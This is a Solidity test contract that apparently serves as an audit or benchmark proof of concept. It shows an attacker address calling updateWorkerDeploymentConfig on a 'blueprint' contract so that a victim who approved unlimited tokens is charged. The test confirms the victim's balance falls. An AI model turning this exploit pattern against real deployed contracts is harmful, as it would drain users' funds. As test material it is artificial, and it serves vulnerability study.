// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L08_r1 is ExhibitHarness {
    address alice;
    address attacker;
    address worker;
    bytes32 projId;
    bytes32 reqId;

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        attacker = address(0xB0B);
        worker = address(0xCAFE);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setupPayment();
        _fundAlice();
        _createAgent();
        _workerPickup();

        uint256 aliceBefore = mockToken.balanceOf(alice);
        vm.prank(attacker);
        bool ok;
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), projId, reqId, "config") {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "direct path call failed");
        assertLt(mockToken.balanceOf(alice), aliceBefore, "alice not charged");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        projId = keccak256("proj");
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(projId, "proposal", address(0), "server", address(mockToken));
    }

    function _workerPickup() private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);
    }
}
